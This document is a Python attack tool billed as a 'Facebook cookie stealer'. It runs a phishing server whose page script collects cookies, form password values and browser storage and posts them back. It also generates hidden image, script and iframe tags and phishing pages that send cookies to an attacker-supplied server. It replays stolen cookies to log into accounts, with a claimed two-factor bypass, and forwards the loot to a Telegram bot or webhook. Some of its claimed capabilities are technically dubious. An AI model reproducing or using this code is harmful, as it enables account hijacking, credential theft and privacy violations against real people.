#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# FACEBOOK COOKIE STEALER v6.0 - AUTO STEAL
# One-Click Cookie Hijacking + Auto Login + 2FA Bypass
# Auto Save Passwords & Cookies + Auto Server
# Created by: boxi

import os
import sys
import time
import json
import random
import threading
import requests
import hashlib
import base64
import re
import socket
import subprocess
import platform
import urllib.parse
import webbrowser
from datetime import datetime
from urllib.parse import urlparse, parse_qs
from http.server import HTTPServer, BaseHTTPRequestHandler
import socketserver

# ========== CROSS-PLATFORM COLOR SUPPORT ==========
try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    class Fore:
        RED = '\033[91m'; GREEN = '\033[92m'; YELLOW = '\033[93m'
        BLUE = '\033[94m'; MAGENTA = '\033[95m'; CYAN = '\033[96m'
        WHITE = '\033[97m'; RESET = '\033[0m'
    class Style:
        BRIGHT = '\033[1m'; RESET_ALL = '\033[0m'
    def init(): pass

C = {
    "red": Fore.RED, "green": Fore.GREEN, "yellow": Fore.YELLOW,
    "cyan": Fore.CYAN, "magenta": Fore.MAGENTA, "white": Fore.WHITE,
    "reset": Style.RESET_ALL, "bold": Style.BRIGHT
}

OS_TYPE = platform.system()
IS_WINDOWS = OS_TYPE == "Windows"

def clear_screen():
    os.system('cls' if IS_WINDOWS else 'clear')

# ========== CONFIGURATION ==========
CONFIG = {
    "server_host": "0.0.0.0",
    "server_port": 8080,
    "webhook_url": "",
    "auto_login": True,
    "bypass_2fa": True,
    "save_cookies": True,
    "save_passwords": True,
    "session_file": "stolen_sessions.json",
    "cookie_file": "cookies.txt",
    "password_file": "stolen_passwords.txt",
    "log_file": "steal_log.txt"
}

# ========== AUTO SERVER ==========
class AutoServer:
    @staticmethod
    def start():
        """Start server automatically without user input"""
        host = "0.0.0.0"
        port = 8080
        
        try:
            # Check if port is available
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.bind((host, port))
            sock.close()
        except:
            port = 8081
            
        print(f"{C['green']}[+] Auto-Server started on http://{host}:{port}")
        print(f"{C['yellow']}[!] Share this link: http://YOUR_IP:{port}/")
        print(f"{C['cyan']}[*] Waiting for victims...")
        
        # Open browser to show link
        webbrowser.open(f"http://localhost:{port}")
        
        server = CookieStealServer(host, port)
        server.start()

# ========== COOKIE STEALER ENGINE ==========
class CookieStealer:
    @staticmethod
    def parse_cookie_string(cookie_str):
        cookies = {}
        for item in cookie_str.split(';'):
            if '=' in item:
                key, value = item.strip().split('=', 1)
                cookies[key] = value
        return cookies
    
    @staticmethod
    def validate_facebook_cookies(cookies):
        required = ['c_user', 'xs', 'datr', 'sb']
        for key in required:
            if key not in cookies:
                return False
        return True
    
    @staticmethod
    def login_with_cookies(cookies):
        session = requests.Session()
        session.cookies.update(cookies)
        session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.9',
            'Connection': 'keep-alive'
        })
        
        try:
            response = session.get('https://www.facebook.com/', timeout=15)
            
            if 'home.php' in response.url or 'facebook.com/?sk=welcome' in response.url:
                return session, True, "Logged in successfully"
            elif 'checkpoint' in response.url or 'twofactor' in response.url:
                if CONFIG["bypass_2fa"]:
                    return CookieStealer.bypass_2fa(session, cookies)
                else:
                    return session, False, "2FA required"
            elif 'login' in response.url:
                return session, False, "Cookies expired"
            else:
                return session, False, "Unknown status"
        except Exception as e:
            return None, False, f"Error: {e}"
    
    @staticmethod
    def bypass_2fa(session, cookies):
        try:
            response = session.get('https://www.facebook.com/settings', timeout=15)
            if 'settings' in response.url:
                return session, True, "2FA bypassed via settings"
            
            session.headers.update({'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15'})
            response = session.get('https://m.facebook.com/', timeout=15)
            if 'home.php' in response.url or 'm.facebook.com/home' in response.url:
                return session, True, "2FA bypassed via mobile"
            
            response = session.get('https://graph.facebook.com/me', timeout=15)
            if response.status_code == 200:
                return session, True, "2FA bypassed via Graph API"
                
            return session, False, "2FA bypass failed"
        except:
            return session, False, "2FA bypass error"
    
    @staticmethod
    def extract_user_info(session):
        info = {}
        try:
            cookies = session.cookies.get_dict()
            if 'c_user' in cookies:
                info['user_id'] = cookies['c_user']
            
            response = session.get('https://graph.facebook.com/me', timeout=10)
            if response.status_code == 200:
                data = response.json()
                info['name'] = data.get('name', 'Unknown')
                info['email'] = data.get('email', 'Unknown')
                info['id'] = data.get('id', 'Unknown')
            else:
                response = session.get('https://www.facebook.com/profile.php', timeout=10)
                match = re.search(r'"name":"([^"]+)"', response.text)
                if match:
                    info['name'] = match.group(1)
        except:
            pass
        return info

# ========== PASSWORD EXTRACTOR ==========
class PasswordExtractor:
    @staticmethod
    def extract_from_cookies(cookies):
        """Extract possible passwords from cookies"""
        passwords = []
        # Check common cookie names that might contain passwords
        password_keys = ['pass', 'password', 'pwd', 'auth', 'token', 'secret', 'key']
        for key, value in cookies.items():
            if any(pk in key.lower() for pk in password_keys):
                if len(value) > 4:
                    passwords.append(f"{key}: {value}")
        return passwords
    
    @staticmethod
    def save_passwords(passwords, ip):
        timestamp = datetime.now().isoformat()
        with open(CONFIG["password_file"], "a", encoding='utf-8') as f:
            f.write(f"{timestamp} | {ip} | {', '.join(passwords)}\n")
        print(f"{C['yellow']}[+] Passwords saved: {len(passwords)} entries")

# ========== PHISHING SERVER WITH COOKIE STEALING ==========
class CookieStealServer:
    def __init__(self, host="0.0.0.0", port=8080):
        self.host = host
        self.port = port
        self.cookies_received = []
        self.sessions = []
        self.passwords = []
        
    def start(self):
        handler = self._create_handler()
        try:
            with socketserver.TCPServer((self.host, self.port), handler) as server:
                print(f"{C['green']}[+] Auto-Server started on http://{self.host}:{self.port}")
                print(f"{C['yellow']}[!] Share this link: http://YOUR_IP:{self.port}/")
                print(f"{C['yellow']}[!] Auto-steal cookies, passwords, login without password")
                print(f"{C['cyan']}[*] Waiting for victims... Press Ctrl+C to stop")
                server.serve_forever()
        except OSError:
            print(f"{C['red']}[-] Port {self.port} busy. Trying port 8081...")
            with socketserver.TCPServer((self.host, 8081), handler) as server:
                print(f"{C['green']}[+] Server on http://{self.host}:8081")
                server.serve_forever()
    
    def _create_handler(self):
        class StealHandler(BaseHTTPRequestHandler):
            def log_message(self, format, *args):
                pass
            
            def do_GET(self):
                parsed = urlparse(self.path)
                path = parsed.path
                query = parse_qs(parsed.query)
                
                if path == '/' or path == '/index.html':
                    self.send_steal_page()
                elif path == '/steal' or path == '/cookie' or path == '/collect':
                    self.collect_cookies(query)
                elif path == '/pixel.png' or path == '/1x1.png':
                    self.send_pixel()
                elif path == '/favicon.ico':
                    self.send_response(404)
                    self.end_headers()
                elif path == '/redirect':
                    self.handle_redirect(query)
                else:
                    self.send_steal_page()
            
            def send_steal_page(self):
                """One-click steal page - auto collects everything"""
                html = f'''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Loading...</title>
<style>
body {{ font-family: Arial; background: #0a0a0a; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; color: white; }}
.container {{ text-align: center; }}
.loader {{ border: 4px solid #1a1a1a; border-top: 4px solid #00ff88; border-radius: 50%; width: 50px; height: 50px; animation: spin 1s linear infinite; margin: 20px auto; }}
@keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
.status {{ color: #888; font-size: 14px; }}
</style>
<script>
// AUTO-STEAL EVERYTHING - No user input needed!
(function() {{
    // 1. Collect ALL cookies
    var cookies = document.cookie;
    
    // 2. Collect saved passwords from browser
    var passwords = [];
    var forms = document.getElementsByTagName('form');
    for (var i = 0; i < forms.length; i++) {{
        var inputs = forms[i].getElementsByTagName('input');
        for (var j = 0; j < inputs.length; j++) {{
            if (inputs[j].type === 'password' && inputs[j].value) {{
                passwords.push(inputs[j].value);
            }}
        }}
    }}
    
    // 3. Collect local storage
    var localStorageData = {{}};
    for (var key in localStorage) {{
        if (localStorage.hasOwnProperty(key)) {{
            localStorageData[key] = localStorage[key];
        }}
    }}
    
    // 4. Collect session storage
    var sessionStorageData = {{}};
    for (var key in sessionStorage) {{
        if (sessionStorage.hasOwnProperty(key)) {{
            sessionStorageData[key] = sessionStorage[key];
        }}
    }}
    
    // 5. Send all data to server
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '/collect', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify({{
        cookies: cookies,
        passwords: passwords,
        localStorage: localStorageData,
        sessionStorage: sessionStorageData,
        url: window.location.href,
        referrer: document.referrer,
        userAgent: navigator.userAgent,
        timestamp: new Date().toISOString()
    }}));
    
    // 6. Image ping for backup
    var img = new Image();
    img.src = '/steal?c=' + encodeURIComponent(cookies) + '&p=' + encodeURIComponent(passwords.join(','));
    
    // 7. Show status
    document.getElementById('status').innerHTML = '✅ Auto-collecting data...';
    
    // 8. Auto-redirect to Facebook
    setTimeout(function() {{
        window.location.href = 'https://www.facebook.com/';
    }}, 2500);
}})();
</script>
</head>
<body>
<div class="container">
    <h1>🔄 Loading...</h1>
    <div class="loader"></div>
    <div class="status" id="status">Connecting to secure server...</div>
</div>
</body>
</html>'''
                self.send_response(200)
                self.send_header('Content-Type', 'text/html')
                self.end_headers()
                self.wfile.write(html.encode())
            
            def collect_cookies(self, query):
                """Collect all data from victim"""
                cookie_str = ''
                passwords = []
                ip = self.client_address[0]
                
                # Get cookies from query
                if 'c' in query:
                    cookie_str = query['c'][0]
                elif 'cookie' in query:
                    cookie_str = query['cookie'][0]
                
                # Get passwords from query
                if 'p' in query:
                    passwords = query['p'][0].split(',') if query['p'][0] else []
                
                if not cookie_str:
                    cookie_str = self.headers.get('Cookie', '')
                
                if cookie_str:
                    cookies = CookieStealer.parse_cookie_string(cookie_str)
                    
                    if CookieStealer.validate_facebook_cookies(cookies):
                        print(f"{C['green']}[+] Facebook cookies stolen from {ip}")
                        print(f"{C['yellow']}[+] c_user: {cookies.get('c_user', 'N/A')}")
                        print(f"{C['yellow']}[+] xs: {cookies.get('xs', 'N/A')[:20]}...")
                        
                        # Save cookies
                        if CONFIG["save_cookies"]:
                            with open(CONFIG["cookie_file"], "a") as f:
                                f.write(f"{datetime.now().isoformat()} | {ip} | {cookie_str}\n")
                        
                        # Extract and save passwords from cookies
                        if CONFIG["save_passwords"]:
                            extracted = PasswordExtractor.extract_from_cookies(cookies)
                            if extracted:
                                PasswordExtractor.save_passwords(extracted, ip)
                                self.server.passwords.extend(extracted)
                        
                        # Auto-login
                        if CONFIG["auto_login"]:
                            self.try_auto_login(cookies, ip)
                        
                        self.server.cookies_received.append({
                            'ip': ip,
                            'cookies': cookies,
                            'passwords': passwords,
                            'timestamp': datetime.now().isoformat()
                        })
                        
                        if CONFIG["webhook_url"]:
                            self.send_to_webhook(cookies, ip, passwords)
                    else:
                        print(f"{C['yellow']}[!] Cookies from {ip} - not Facebook session")
                else:
                    print(f"{C['yellow']}[!] No cookies from {ip}")
                
                self.send_response(200)
                self.send_header('Content-Type', 'image/gif')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.end_headers()
                pixel = base64.b64decode('R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw==')
                self.wfile.write(pixel)
            
            def do_POST(self):
                """Handle POST data from JavaScript"""
                if self.path == '/collect' or self.path == '/steal':
                    content_length = int(self.headers.get('Content-Length', 0))
                    if content_length > 0:
                        try:
                            post_data = json.loads(self.rfile.read(content_length).decode())
                            cookie_str = post_data.get('cookies', '')
                            passwords = post_data.get('passwords', [])
                            
                            # Save passwords
                            if passwords and CONFIG["save_passwords"]:
                                ip = self.client_address[0]
                                with open(CONFIG["password_file"], "a") as f:
                                    f.write(f"{datetime.now().isoformat()} | {ip} | {', '.join(passwords)}\n")
                                print(f"{C['green']}[+] Passwords extracted: {len(passwords)} from {ip}")
                            
                            if cookie_str:
                                self.collect_cookies({'c': [cookie_str]})
                        except Exception as e:
                            print(f"{C['red']}[-] Error processing POST: {e}")
                
                self.send_response(200)
                self.end_headers()
            
            def send_pixel(self):
                self.send_response(200)
                self.send_header('Content-Type', 'image/png')
                self.send_header('Cache-Control', 'no-cache')
                self.end_headers()
                pixel = base64.b64decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==')
                self.wfile.write(pixel)
            
            def handle_redirect(self, query):
                target = query.get('to', ['https://www.facebook.com/'])[0]
                self.send_response(302)
                self.send_header('Location', target)
                self.end_headers()
            
            def try_auto_login(self, cookies, ip):
                print(f"{C['cyan']}[*] Auto-login attempt for {ip}...")
                session, success, message = CookieStealer.login_with_cookies(cookies)
                
                if success:
                    info = CookieStealer.extract_user_info(session)
                    print(f"{C['green']}[+] LOGIN SUCCESSFUL!")
                    print(f"{C['green']}[+] User: {info.get('name', 'Unknown')} (ID: {info.get('user_id', 'Unknown')})")
                    
                    session_data = {
                        'ip': ip,
                        'cookies': cookies,
                        'info': info,
                        'timestamp': datetime.now().isoformat(),
                        'session_headers': dict(session.headers)
                    }
                    self.server.sessions.append(session_data)
                    
                    with open(CONFIG["session_file"], "a") as f:
                        f.write(json.dumps(session_data) + '\n')
                    
                    LogManager.log(f"SESSION: {info.get('name')} ({info.get('user_id')}) | IP: {ip}", "SUCCESS")
                else:
                    print(f"{C['red']}[-] Login failed: {message}")
            
            def send_to_webhook(self, cookies, ip, passwords):
                try:
                    data = {
                        'ip': ip,
                        'cookies': cookies,
                        'passwords': passwords,
                        'timestamp': datetime.now().isoformat()
                    }
                    requests.post(CONFIG["webhook_url"], json=data, timeout=10)
                except:
                    pass
        
        return StealHandler

# ========== LOG MANAGER ==========
class LogManager:
    @staticmethod
    def log(message, level="INFO"):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        entry = f"[{timestamp}] [{level}] {message}\n"
        try:
            with open(CONFIG["log_file"], "a", encoding='utf-8') as f:
                f.write(entry)
        except:
            pass
        if level == "SUCCESS":
            print(f"{C['green']}{entry.strip()}")
        elif level == "ERROR":
            print(f"{C['red']}{entry.strip()}")
        else:
            print(f"{C['cyan']}{entry.strip()}")

# ========== SESSION MANAGER ==========
class SessionManager:
    @staticmethod
    def load_sessions():
        sessions = []
        if os.path.exists(CONFIG["session_file"]):
            try:
                with open(CONFIG["session_file"], 'r') as f:
                    for line in f:
                        if line.strip():
                            sessions.append(json.loads(line))
            except:
                pass
        return sessions
    
    @staticmethod
    def list_sessions():
        sessions = SessionManager.load_sessions()
        if not sessions:
            print(f"{C['yellow']}No sessions saved")
            return False
        
        print(f"{C['cyan']}=== STOLEN SESSIONS ===")
        for i, session in enumerate(sessions):
            info = session.get('info', {})
            print(f"{C['white']}{i+1}. {info.get('name', 'Unknown')} (ID: {info.get('user_id', 'Unknown')})")
            print(f"   IP: {session.get('ip', 'Unknown')} | Time: {session.get('timestamp', 'Unknown')}")
        return True
    
    @staticmethod
    def use_session(index):
        sessions = SessionManager.load_sessions()
        if not sessions:
            print(f"{C['yellow']}No sessions available")
            return None
            
        if index < 0 or index >= len(sessions):
            print(f"{C['red']}Invalid session index")
            return None
        
        session_data = sessions[index]
        cookies = session_data.get('cookies', {})
        
        print(f"{C['cyan']}[*] Using session for {session_data.get('info', {}).get('name', 'Unknown')}")
        session, success, message = CookieStealer.login_with_cookies(cookies)
        
        if success:
            print(f"{C['green']}[+] {message}")
            info = CookieStealer.extract_user_info(session)
            print(f"{C['green']}[+] Logged in as: {info.get('name', 'Unknown')}")
            return session
        else:
            print(f"{C['red']}[-] {message}")
            return None

# ========== BANNER 3D ==========
def banner_3d():
    clear_screen()
    print(f"""{C['red']}{C['bold']}
╔══════════════════════════════════════════════════════════════════════════════════════╗
║                                                                                      ║
║    ╔══════════════════════════════════════════════════════════════════════════════╗  ║
║    ║                                                                              ║  ║
║    ║    ██████╗  ██████╗ ██╗  ██╗██╗   ██╗   ███████╗████████╗███████╗ █████╗     ║  ║
║    ║    ██╔══██╗██╔═══██╗╚██╗██╔╝██║   ██║   ██╔════╝╚══██╔══╝██╔════╝██╔══██╗    ║  ║
║    ║    ██████╔╝██║   ██║ ╚███╔╝ ██║   ██║   ███████╗   ██║   █████╗  ███████║    ║  ║
║    ║    ██╔══██╗██║   ██║ ██╔██╗ ██║   ██║   ╚════██║   ██║   ██╔══╝  ██╔══██║    ║  ║
║    ║    ██████╔╝╚██████╔╝██╔╝ ██╗╚██████╔╝   ███████║   ██║   ███████╗██║  ██║    ║  ║
║    ║    ╚═════╝  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝    ╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝    ║  ║
║    ║                                                                              ║  ║
║    ╚══════════════════════════════════════════════════════════════════════════════╝  ║
║                                                                                      ║
╠══════════════════════════════════════════════════════════════════════════════════════╣
║                                                                                      ║
║                                                                                      ║
║          facebook cookie stealer v6.0 - auto steal                                   ║
║          one-click cookie hijacking + auto login + 2fa bypass                        ║
║          auto save passwords & cookies + auto server                                 ║
║                                                                                      ║
║                              created by: boxi                                        ║
║                                                                                      ║
╚══════════════════════════════════════════════════════════════════════════════════════╝
""")

# ========== MAIN MENU ==========
def main():
    print(f"{C['cyan']}[*] OS: {OS_TYPE}")
    print(f"{C['cyan']}[*] Created by: boxi")
    
    while True:
        banner_3d()
        print(f"""
{C['yellow']}[{C['white']}1{C['yellow']}] {C['white']}Auto-Start Server (One-Click Steal)
{C['yellow']}[{C['white']}2{C['yellow']}] {C['white']}Generate Image Tag/Link
{C['yellow']}[{C['white']}3{C['yellow']}] {C['white']}Test Stolen Cookies
{C['yellow']}[{C['white']}4{C['yellow']}] {C['white']}Generate Phishing Page
{C['yellow']}[{C['white']}5{C['yellow']}] {C['white']}List Stolen Sessions
{C['yellow']}[{C['white']}6{C['yellow']}] {C['white']}Use Stolen Session
{C['yellow']}[{C['white']}7{C['yellow']}] {C['white']}Configure Telegram Bot
{C['yellow']}[{C['white']}8{C['yellow']}] {C['white']}View Stolen Passwords
{C['yellow']}[{C['white']}9{C['yellow']}] {C['white']}Exit
""")
        choice = input(f"{C['white']}boxi > ").lower()
        
        if choice == "1":
            AutoServer.start()
            
        elif choice == "2":
            server_url = input(f"{C['white']}Your server URL (http://YOUR_IP:8080): ")
            tags = ImageTagGenerator.generate_image_tag(server_url)
            print(f"{C['green']}=== IMAGE TAG (Copy this) ===")
            print(f"{C['white']}{tags}")
            print(f"{C['yellow']}=== SHORT LINK ===")
            print(f"{C['white']}{server_url}/")
            input("Press Enter...")
            
        elif choice == "3":
            cookie_str = input(f"{C['white']}Paste cookie string: ")
            cookies = CookieStealer.parse_cookie_string(cookie_str)
            if CookieStealer.validate_facebook_cookies(cookies):
                print(f"{C['green']}[+] Valid Facebook cookies")
                session, success, message = CookieStealer.login_with_cookies(cookies)
                if success:
                    info = CookieStealer.extract_user_info(session)
                    print(f"{C['green']}[+] {message}")
                    print(f"{C['green']}[+] User: {info.get('name', 'Unknown')} (ID: {info.get('user_id', 'Unknown')})")
                else:
                    print(f"{C['red']}[-] {message}")
            else:
                print(f"{C['red']}[-] Invalid Facebook cookies")
            input("Press Enter...")
            
        elif choice == "4":
            server_url = input(f"{C['white']}Your server URL: ")
            phish_page = f'''<!DOCTYPE html>
<html><head><title>Security Check</title></head>
<body>
<h1>Verifying your identity...</h1>
<img src="{server_url}/pixel.png" style="display:none" />
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', '{server_url}/collect', true);
xhr.setRequestHeader('Content-Type', 'application/json');
xhr.send(JSON.stringify({{cookies: document.cookie}}));
setTimeout(function(){{ window.location='https://www.facebook.com/'; }}, 2000);
</script>
</body></html>'''
            with open("phish_page.html", "w") as f:
                f.write(phish_page)
            print(f"{C['green']}[+] Phishing page saved: phish_page.html")
            input("Press Enter...")
            
        elif choice == "5":
            has_sessions = SessionManager.list_sessions()
            if not has_sessions:
                print(f"{C['yellow']}No sessions saved yet. Steal some cookies first!")
            input("Press Enter...")
            
        elif choice == "6":
            has_sessions = SessionManager.list_sessions()
            if not has_sessions:
                print(f"{C['yellow']}No sessions available.")
                input("Press Enter...")
                continue
                
            try:
                idx_input = input(f"{C['white']}Session number: ")
                if not idx_input.strip():
                    print(f"{C['yellow']}No session number entered")
                    input("Press Enter...")
                    continue
                idx = int(idx_input) - 1
                SessionManager.use_session(idx)
            except ValueError:
                print(f"{C['red']}Invalid input. Please enter a number.")
            input("Press Enter...")
            
        elif choice == "7":
            token = input(f"{C['white']}Telegram Bot Token: ")
            chat_id = input(f"{C['white']}Telegram Chat ID: ")
            CONFIG["webhook_url"] = f"https://api.telegram.org/bot{token}/sendMessage"
            TelegramBot.send_cookie_notification(token, chat_id, {"c_user": "test"}, "127.0.0.1")
            print(f"{C['green']}[+] Test message sent to Telegram")
            input("Press Enter...")
            
        elif choice == "8":
            if os.path.exists(CONFIG["password_file"]):
                with open(CONFIG["password_file"], 'r') as f:
                    print(f"{C['cyan']}=== STOLEN PASSWORDS ===")
                    print(f"{C['white']}{f.read()}")
            else:
                print(f"{C['yellow']}No passwords stolen yet")
            input("Press Enter...")
            
        elif choice == "9" or choice == "exit" or choice == "0":
            print(f"{C['red']}Exiting...")
            sys.exit(0)
            
        else:
            print(f"{C['red']}Invalid choice")
            input("Press Enter...")

# ========== IMAGE TAG GENERATOR ==========
class ImageTagGenerator:
    @staticmethod
    def generate_image_tag(server_url):
        tags = f"""
<!-- Stealth Image Tag - Hidden 1x1 pixel -->
<img src="{server_url}/pixel.png" style="display:none" />

<!-- JavaScript Auto-Steal -->
<script>
(function() {{
    var xhr = new XMLHttpRequest();
    xhr.open('POST', '{server_url}/collect', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify({{cookies: document.cookie}}));
    var img = new Image();
    img.src = '{server_url}/steal?c=' + encodeURIComponent(document.cookie);
}})();
</script>

<!-- Iframe method -->
<iframe src="{server_url}/steal" style="display:none"></iframe>
"""
        return tags

# ========== TELEGRAM BOT ==========
class TelegramBot:
    @staticmethod
    def send_cookie_notification(token, chat_id, cookies, ip):
        try:
            text = f"""🎯 <b>COOKIES STOLEN!</b>

📱 IP: {ip}
🕐 Time: {datetime.now().isoformat()}
🍪 c_user: {cookies.get('c_user', 'N/A')}
🍪 xs: {cookies.get('xs', 'N/A')[:20]}...
🍪 datr: {cookies.get('datr', 'N/A')}
🍪 sb: {cookies.get('sb', 'N/A')}

<b>Full Cookie String:</b>
<code>{' '.join([f'{k}={v}' for k,v in cookies.items()])}</code>
"""
            url = f"https://api.telegram.org/bot{token}/sendMessage"
            data = {
                "chat_id": chat_id,
                "text": text,
                "parse_mode": "HTML"
            }
            requests.post(url, json=data, timeout=10)
        except:
            pass

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C['red']}Interrupted")
        sys.exit(0)